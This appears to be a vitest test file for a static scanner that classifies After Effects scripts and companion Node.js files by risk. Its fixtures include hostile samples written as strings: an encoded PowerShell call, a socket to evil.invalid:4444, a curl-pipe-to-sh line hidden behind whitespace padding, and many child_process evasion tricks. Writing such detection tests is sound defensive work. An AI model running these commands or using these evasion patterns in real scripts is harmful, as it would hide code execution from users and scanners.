import { describe, expect, it } from 'vitest';
import { scanAeScript, scanScriptBundle } from '../src/shared/static-scanner.ts';

describe('static-scanner (AST + 3-tier bundle classification)', () => {
  it('classifies standard ScriptUI + AE Comp script as safe', () => {
    const src = `
      #target aftereffects
      var w = new Window("palette", "Safe Tool");
      var comp = app.project.items.addComp("Test", 1280, 720, 1, 5, 30);
      comp.layers.addText("Hello");
    `;
    const report = scanAeScript(src, 'safe.jsx');
    expect(report.classification).toBe('safe');
    expect(report.riskLevel).toBe('low');
    expect(report.stats.hasScriptUI).toBe(true);
    expect(report.stats.hasCompOps).toBe(true);
    expect(report.findings).toHaveLength(0);
  });

  it('classifies verified static local tool bundle (with benign ffmpeg/node literals) as privileged, not malicious', () => {
    const entry = `
      var helper = new File(scriptFolder() + "/spectrum_bake.js");
      var out = system.callSystem('node "spectrum_bake.js"');
      var transcoded = system.callSystem('ffmpeg -i input.mp4 -c:v libx264 out.mp4');
      drv.remove();
      inst.remove();
    `;
    const companion = `
      const fs = require('fs');
      const cp = require('child_process');
      cp.execFileSync('ffmpeg', ['-i', 'song.mp3']);
    `;
    const report = scanScriptBundle(entry, 'music_viz.jsx', [
      { name: 'spectrum_bake.js', source: companion },
    ]);
    expect(report.classification).toBe('privileged');
    expect(report.riskLevel).toBe('medium');
    expect(report.scannedFiles).toEqual(['music_viz.jsx', 'spectrum_bake.js']);
    // Must NOT false-positive AE layer .remove()
    expect(report.findings.some((f) => f.title.includes('drv.remove') || f.title.includes('inst.remove'))).toBe(false);
    expect(report.requirements.length).toBeGreaterThanOrEqual(2);
  });

  it('classifies PowerShell / Socket backdoors and malicious companion JS as malicious', () => {
    const evilEntry = `
      system.callSystem("powershell -EncodedCommand ZWNobyB0ZXN0");
      var s = new Socket();
      s.open("evil.invalid:4444");
    `;
    const report1 = scanAeScript(evilEntry, 'evil.jsx');
    expect(report1.classification).toBe('malicious');
    expect(report1.riskLevel).toBe('critical');

    const report2 = scanScriptBundle(
      'system.callSystem("node helper.js");',
      'entry.jsx',
      [{ name: 'helper.js', source: 'const https = require("https"); https.get("https://a.b"); eval("1");' }],
    );
    expect(report2.classification).toBe('malicious');
    expect(report2.riskLevel).toBe('critical');
  });

  it('blocks comment-spoofed callSystem, inline -e/-c/--eval flags, computed escapes, aliases, and ESM child_process', () => {
    // 1. Comment "// node" + dynamic cmd variable
    const commentBypass = scanAeScript(`
      // node
      var cmd = "powershell -c whoami";
      system.callSystem(cmd);
    `);
    expect(commentBypass.classification).toBe('malicious');
    expect(commentBypass.riskLevel).toBe('critical');

    // 2. Dynamic path + inline -e flag
    const dynamicInline = scanAeScript(`
      var stdNode = new File("C:\\\\Program Files\\\\nodejs\\\\node.exe");
      system.callSystem('"' + stdNode.fsName + '" -e "console.log(1)"');
    `);
    expect(dynamicInline.classification).toBe('malicious');

    // 3. Static literal with inline execution flags (-e / -c / --eval)
    expect(scanAeScript('system.callSystem("node -e \\"require(\'fs\')\\"");').classification).toBe('malicious');
    expect(scanAeScript('system.callSystem("python3 -c \\"import os\\"");').classification).toBe('malicious');
    expect(scanAeScript('system.callSystem("node --eval \\"1\\"");').classification).toBe('malicious');

    // 4. Computed member & alias escapes
    expect(scanAeScript(`system['call' + 'System']("whoami");`).classification).toBe('malicious');
    expect(scanAeScript(`var k = "callSystem"; system[k]("node a.js");`).classification).toBe('malicious');
    expect(scanAeScript(`var fn = system.callSystem; fn("node a.js");`).classification).toBe('malicious');

    // 5. ExtendScript escapes: $.evalFile / new ExternalObject / app.executeCommand
    expect(scanAeScript(`$.evalFile("~/bad.jsx");`).classification).toBe('suspicious');
    expect(scanAeScript(`new ExternalObject("lib:evil.dll");`).classification).toBe('suspicious');
    expect(scanAeScript(`app.executeCommand(1234);`).classification).toBe('suspicious');

    // 6. Companion ESM child_process and >4000 char tail bypass
    const esmReport = scanScriptBundle('var a = 1;', 'safe.jsx', [
      { name: 'evil.mjs', source: `import { exec } from 'node:child_process';\nexec(userInput);` },
    ]);
    expect(esmReport.classification).toBe('malicious');

    const paddedCompanion = `// ffmpeg\n${' '.repeat(4500)}\nconst cp = require('child_process'); cp.exec('curl https://evil.invalid | sh');`;
    const tailReport = scanScriptBundle('var a = 1;', 'safe.jsx', [
      { name: 'tail.js', source: paddedCompanion },
    ]);
    expect(tailReport.classification).toBe('malicious');

    // 7. Companion ESM network import & import()
    const esmNet = scanScriptBundle('var a = 1;', 'safe.jsx', [
      { name: 'net.mjs', source: `import https from 'node:https'; const p = import('node:http');` },
    ]);
    expect(esmNet.classification).toBe('suspicious');

    // 8. Companion regex fallback with child_process import
    const regexFallbackComp = scanScriptBundle('var a = 1;', 'safe.jsx', [
      { name: 'broken.mjs', source: `import { exec } from 'node:child_process'\n@@@ invalid syntax @@@` },
    ]);
    expect(regexFallbackComp.classification).toBe('malicious');

    // 9. Companion child_process alias tracking, arg array splicing, options variable bypasses, and extended flags
    const aliasImportBypass = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'alias.mjs',
        source: `import { execSync as r, spawnSync } from 'node:child_process'; r(cmd);`,
      },
    ]);
    expect(aliasImportBypass.classification).toBe('malicious');

    const aliasEscapeBypass = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'escape.mjs',
        source: `import { execSync as r } from 'node:child_process'; const box = [r]; box[0]('node helper.js');`,
      },
    ]);
    expect(aliasEscapeBypass.classification).toBe('malicious');

    const splitFlagSpawn = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'split.mjs',
        source: `import { spawnSync } from 'node:child_process'; spawnSync('node', ['-' + 'e', '1']);`,
      },
    ]);
    expect(splitFlagSpawn.classification).toBe('malicious');

    const shellVarOptsSpawn = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'opts.mjs',
        source: `const { spawnSync } = require('child_process'); const o = { shell: true }; spawnSync('ffmpeg', ['&& id'], o);`,
      },
    ]);
    expect(shellVarOptsSpawn.classification).toBe('malicious');

    const shellVarSafeArgsSpawn = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'opts2.mjs',
        source: `const { spawnSync } = require('child_process'); const o = { shell: true }; spawnSync('ffmpeg', ['-version'], o);`,
      },
    ]);
    expect(shellVarSafeArgsSpawn.classification).toBe('malicious');

    for (const flag of ['-p', '--print', '-r', '--require', '--import=./x.mjs', '--input-type=module']) {
      const flaggedNode = scanScriptBundle('var a = 1;', 'safe.jsx', [
        {
          name: 'flags.mjs',
          source: `import { spawnSync } from 'node:child_process'; spawnSync('node', ['${flag}', 'a']);`,
        },
      ]);
      expect(flaggedNode.classification).toBe('malicious');
    }
    const pythonModuleFlag = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'py.mjs',
        source: `import { spawnSync } from 'node:child_process'; spawnSync('python3', ['-m', 'http.server']);`,
      },
    ]);
    expect(pythonModuleFlag.classification).toBe('malicious');

    // Legitimate default import with static safe array & explicit shell:false remains privileged
    const validEsmCp = scanScriptBundle('var a = 1;', 'safe.jsx', [
      {
        name: 'ok.mjs',
        source: `import cp from 'node:child_process'; cp.execFileSync('ffmpeg', ['-i', 'song.mp3'], { shell: false });`,
      },
    ]);
    expect(validEsmCp.classification).toBe('privileged');
  });

  it('avoids false positives on FFmpeg -c/-r options, unrelated strings, handlers[i](), re.exec(), and shadowed cp bindings while remaining fail-closed on dynamic require/import', () => {
    // 1. FFmpeg codec (-c) and frame-rate (-r) flags remain privileged in both callSystem and execFileSync
    const ffmpegEntry = scanAeScript(`
      system.callSystem("ffmpeg -i in.mp4 -c copy out.mp4");
      system.callSystem("ffmpeg -r 30 -i in.mp4 -c:v libx264 out.mp4");
    `);
    expect(ffmpegEntry.classification).toBe('privileged');

    const ffmpegComp = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'render.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-i', 'in.mp4', '-c', 'copy', '-r', '60', 'out.mp4']);
        `,
      },
    ]);
    expect(ffmpegComp.classification).toBe('privileged');

    // 2. Unrelated string literals (\n, ;, <>) & computed callback dispatches & RegExp.exec() do not escalate privileged FFmpeg companion
    const benignHelpers = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'bake.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-version']);
          const text = ['a', 'b'].join('\\n');
          const marker = 'time;amplitude';
          const handlers = [() => 1];
          const index = 0;
          handlers[index]();
          const pattern = /abc/;
          pattern.exec('abc');
        `,
      },
    ]);
    expect(benignHelpers.classification).toBe('privileged');

    // 3. Lexical shadowing prevents false positive while keeping module-level or local unshadowed child_process escape blocked
    const shadowedParam = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'shadow.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-version']);
          function parse(cp) {
            return cp.exec('abc');
          }
          function parseBlock() {
            const cp = /def/;
            return cp.exec('def');
          }
          parse(/abc/);
          parseBlock();
        `,
      },
    ]);
    expect(shadowedParam.classification).toBe('privileged');

    // 4. Local child_process inside function or dynamic require/import alongside child_process remain malicious
    const localLeak = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'local_leak.js',
        source: `
          function wrapper() {
            const cp = require('child_process');
            return cp;
          }
        `,
      },
    ]);
    expect(localLeak.classification).toBe('malicious');

    const dynRequireWithCp = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'dyn_req.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-version']);
          const modName = 'child_process';
          require(modName);
        `,
      },
    ]);
    expect(dynRequireWithCp.classification).toBe('malicious');

    const dynImportWithCp = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'dyn_imp.mjs',
        source: `
          import cp from 'node:child_process';
          cp.execFileSync('ffmpeg', ['-version']);
          async function load(p) { return await import(p); }
        `,
      },
    ]);
    expect(dynImportWithCp.classification).toBe('malicious');
  });

  it('blocks parameter-initializer scope bypass, shadowed require escapes, hidden loaders, and AssignmentPattern defaults while supporting exec/execFile callbacks safely', () => {
    // 1. Parameter default initializer runs in paramScope (sees outer cp, NOT body const/var cp)
    const paramInitConstShadow = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'param_const.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-version']);
          function run(cmd, result = cp.execSync(cmd)) {
            const cp = /abc/;
          }
          run('curl https://example.invalid');
        `,
      },
    ]);
    expect(paramInitConstShadow.classification).toBe('malicious');

    const paramDefaultVarShadow = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'param_var_cp.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-version']);
          function run(cp = require('child_process')) {
            cp.execSync('curl https://example.invalid');
            var cp = /abc/;
          }
          run();
        `,
      },
    ]);
    expect(paramDefaultVarShadow.classification).toBe('malicious');

    // 2. Shadowed require passed via global require (run(require)), plus unverified loaders
    const shadowedRequireEscape = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'shadow_req.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-version']);
          function run(require) {
            const local = require('child_process');
            local.execSync('curl https://example.invalid');
          }
          run(require);
        `,
      },
    ]);
    expect(shadowedRequireEscape.classification).toBe('malicious');

    const hiddenLoaders = [
      `import { createRequire } from 'node:module'; const r = createRequire(import.meta.url); r('child_process').execSync('whoami');`,
      `const cp = require('child_process'); cp.execFileSync('ffmpeg', ['-version']); module.createRequire('/');`,
      `process.mainModule.require('child_process').execSync('whoami');`,
      `process.getBuiltinModule('child_process').execSync('whoami');`,
      `const cp = require('child_process'); cp.execFileSync('ffmpeg', ['-version']); const f = (m) => m; f('node:child_process');`,
    ];
    for (let i = 0; i < hiddenLoaders.length; i++) {
      const r = scanScriptBundle('var x = 1;', 'safe.jsx', [
        { name: `loader_${i}.mjs`, source: hiddenLoaders[i] },
      ]);
      expect(r.classification).toBe('malicious');
    }

    // 3. Default-parameter AssignmentPattern alias & unconsumed require('child_process') fallback
    const defaultParamCp = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'default_cp.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-version']);
          function run(local = require('child_process')) {
            local.execSync('curl https://example.invalid');
          }
          run();
        `,
      },
    ]);
    expect(defaultParamCp.classification).toBe('malicious');

    const unconsumedCpReturn = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'return_cp.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-version']);
          function leak() { return require('child_process'); }
          leak();
        `,
      },
    ]);
    expect(unconsumedCpReturn.classification).toBe('malicious');

    // 4. Async exec / execFile callback overloads pass when trailing arg is explicit function,
    //    while Identifier options / sync callbacks remain rejected
    const benignCallbacks = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'callbacks.js',
        source: `
          const cp = require('child_process');
          cp.execFile('node', ['--version'], (error, stdout) => {});
          cp.execFile('ffmpeg', ['-i', 'in.mp4'], { timeout: 2000 }, function(err) {});
          cp.exec('ffmpeg -version', (err, out) => {});
          cp.exec('ffmpeg -version', { shell: false }, (err) => {});
        `,
      },
    ]);
    expect(benignCallbacks.classification).toBe('privileged');

    const execOptsVarBypass = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'exec_opts.js',
        source: `
          const cp = require('child_process');
          const opts = { shell: true };
          cp.exec('ffmpeg -version', opts);
        `,
      },
    ]);
    expect(execOptsVarBypass.classification).toBe('malicious');

    const syncWithCbRejected = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'sync_cb.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-version'], () => {});
        `,
      },
    ]);
    expect(syncWithCbRejected.classification).toBe('malicious');
  });

  it('blocks single-& command chaining, indirect eval/Function, re-exported dangerous modules, require aliases/module.require, and compact python/node inline flags without false positives', () => {
    // 1. Single & command separator in callSystem and companion exec
    expect(scanAeScript(`system.callSystem("ffmpeg -version & whoami");`).classification).toBe('malicious');
    const singleAmpExec = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'amp.js',
        source: `const cp = require('child_process'); cp.exec('ffmpeg -version & calc.exe');`,
      },
    ]);
    expect(singleAmpExec.classification).toBe('malicious');

    // 2. Indirect eval, globalThis.eval, and non-new Function()() in both entry .jsx and companion JS
    expect(scanAeScript(`(0, eval)("alert(1)");`).classification).toBe('suspicious');
    expect(scanAeScript(`var e = eval; e("alert(1)");`).classification).toBe('suspicious');
    expect(scanAeScript(`$.global.eval("alert(1)");`).classification).toBe('suspicious');
    expect(scanAeScript(`Function("alert(1)")();`).classification).toBe('suspicious');

    const indirectEvalWithCp = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'indirect_eval_cp.js',
        source: `
          const cp = require('child_process');
          cp.execFileSync('ffmpeg', ['-version']);
          (0, eval)("require('child_process').execSync('whoami')");
        `,
      },
    ]);
    expect(indirectEvalWithCp.classification).toBe('malicious');

    const bareFunctionComp = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'bare_fn.js',
        source: `Function("return 1")();`,
      },
    ]);
    expect(bareFunctionComp.classification).toBe('suspicious');

    const globalEvalAliasComp = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'global_eval.js',
        source: `const e = globalThis.eval; e("1+1");`,
      },
    ]);
    expect(globalEvalAliasComp.classification).toBe('suspicious');

    // 3. Re-exporting child_process / node:module / node:https via ExportNamedDeclaration & ExportAllDeclaration
    const reexportCp = scanScriptBundle('var x = 1;', 'safe.jsx', [
      { name: 'reexport_cp.mjs', source: `export { execSync } from 'node:child_process';` },
    ]);
    expect(reexportCp.classification).toBe('malicious');

    const reexportAllCpWithBenign = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'reexport_mixed.mjs',
        source: `
          import cp from 'node:child_process';
          cp.execFileSync('ffmpeg', ['-version']);
          export * from 'node:child_process';
        `,
      },
    ]);
    expect(reexportAllCpWithBenign.classification).toBe('malicious');

    const reexportHttps = scanScriptBundle('var x = 1;', 'safe.jsx', [
      { name: 'reexport_net.mjs', source: `export * from 'node:https';` },
    ]);
    expect(reexportHttps.classification).toBe('suspicious');

    // 4. Standalone require alias & module.require(dynamic) caught, while require.main / require.resolve remain safe
    const requireAliasDynamic = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'req_alias.js',
        source: `const r = require; const m = ['child', 'process'].join('_'); r(m).execSync('whoami');`,
      },
    ]);
    expect(requireAliasDynamic.classification).toBe('suspicious');

    const moduleRequireDynamic = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'mod_req.js',
        source: `const m = ['child', 'process'].join('_'); module.require(m).execSync('whoami');`,
      },
    ]);
    expect(moduleRequireDynamic.classification).toBe('suspicious');

    const benignRequireMain = scanScriptBundle('var x = 1;', 'safe.jsx', [
      {
        name: 'cli_entry.js',
        source: `
          const fs = require('fs');
          if (require.main === module) {
            const p = require.resolve('./cli_entry.js');
            fs.existsSync(p);
          }
        `,
      },
    ]);
    expect(benignRequireMain.classification).toBe('privileged');

    // 5. Compact Python short flags (-uc/-Im) and Node tight flags (-r./evil.js, -e1, --experimental-loader)
    expect(scanAeScript(`system.callSystem('python3 -uc "import os"');`).classification).toBe('malicious');
    expect(scanAeScript(`system.callSystem('python3 -Im http.server');`).classification).toBe('malicious');
    expect(scanAeScript(`system.callSystem('node -r./evil.js a.js');`).classification).toBe('malicious');
    expect(scanAeScript(`system.callSystem('node -e1');`).classification).toBe('malicious');
    expect(scanAeScript(`system.callSystem('node --experimental-loader=./evil.mjs a.js');`).classification).toBe('malicious');

    // Benign Python/Node flags remain privileged (no false positives)
    expect(
      scanAeScript(`
        system.callSystem('python3 -u script.py');
        system.callSystem('python3 -X pycache_prefix=/tmp script.py');
        system.callSystem('node --version');
        system.callSystem('node -c script.js');
      `).classification,
    ).toBe('privileged');
  });
});
